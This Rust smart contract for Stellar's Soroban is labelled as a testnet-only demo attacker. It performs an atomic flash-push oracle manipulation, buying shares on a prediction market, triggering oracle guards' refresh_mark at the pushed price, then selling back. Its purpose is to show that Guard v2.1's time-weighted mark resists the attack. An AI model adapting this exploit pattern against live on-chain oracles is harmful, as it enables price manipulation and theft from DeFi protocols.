//! # Demo attacker (testnet demo only)
//!
//! The flash push that Weekend Guard v2.1 closes: in **one transaction**, buy the
//! top range on Weekend Bell (the LMSR mark jumps), call the permissionless
//! `refresh_mark` on each guard given, then sell the same shares back (the mark
//! returns; LMSR is path-independent, so the round trip costs only the fees).
//!
//! `npm run demo:attack:atomic` runs it against a Guard v2 and a Guard v2.1 in the
//! same transaction: v2 stores the pushed mark (capped at +3%), v2.1 stores the
//! time-weighted mark, which the push did not move.

#![no_std]

#[cfg(test)]
extern crate std;

use soroban_sdk::{
    contract, contractimpl, contracttype, vec, Address, Env, IntoVal, Symbol, Val, Vec,
};

/// SEP-40 price record (same XDR shape as Weekend Bell's and Weekend Guard's).
#[contracttype]
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct PriceData {
    pub price: i128,
    pub timestamp: u64,
}

/// SEP-40 asset (same XDR shape).
#[contracttype]
#[derive(Clone, Debug, Eq, PartialEq)]
pub enum Asset {
    Stellar(Address),
    Other(Symbol),
}

/// What one push saw.
#[contracttype]
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct Outcome {
    /// Weekend Bell's mark before the buy, right after it, and after the sell.
    pub mark_before: i128,
    pub mark_pushed: i128,
    pub mark_after: i128,
    /// What each guard stored (`refresh_mark`'s return), in the order given.
    pub snapshots: Vec<PriceData>,
    /// What the buy cost and the sell returned (with fees), token base units.
    pub paid: i128,
    pub returned: i128,
}

#[contract]
pub struct DemoAttacker;

#[contractimpl]
impl DemoAttacker {
    /// `user` signs (and holds the shares for an instant). `mark_asset` is how to
    /// ask the bell for its mark; `token` is the guards' asset.
    #[allow(clippy::too_many_arguments)]
    pub fn push(
        env: Env,
        user: Address,
        bell: Address,
        market_id: u32,
        mark_asset: Asset,
        shares: Vec<i128>,
        max_cost: i128,
        guards: Vec<Address>,
        token: Address,
    ) -> Outcome {
        user.require_auth();
        let mark = |env: &Env| -> i128 {
            let p: Option<PriceData> = env.invoke_contract(
                &bell,
                &Symbol::new(env, "lastprice"),
                vec![env, mark_asset.into_val(env)],
            );
            p.map(|p| p.price).unwrap_or(0)
        };
        let mark_before = mark(&env);
        let args: Vec<Val> = vec![
            &env,
            user.into_val(&env),
            market_id.into_val(&env),
            shares.into_val(&env),
            max_cost.into_val(&env),
        ];
        let paid: i128 = env.invoke_contract(&bell, &Symbol::new(&env, "buy"), args);
        let mark_pushed = mark(&env);
        let mut snapshots = Vec::new(&env);
        for g in guards.iter() {
            let s: PriceData = env.invoke_contract(
                &g,
                &Symbol::new(&env, "refresh_mark"),
                vec![&env, token.into_val(&env)],
            );
            snapshots.push_back(s);
        }
        let args: Vec<Val> = vec![
            &env,
            user.into_val(&env),
            market_id.into_val(&env),
            shares.into_val(&env),
            0i128.into_val(&env),
        ];
        let returned: i128 = env.invoke_contract(&bell, &Symbol::new(&env, "sell"), args);
        Outcome {
            mark_before,
            mark_pushed,
            mark_after: mark(&env),
            snapshots,
            paid,
            returned,
        }
    }
}

#[cfg(test)]
mod test;
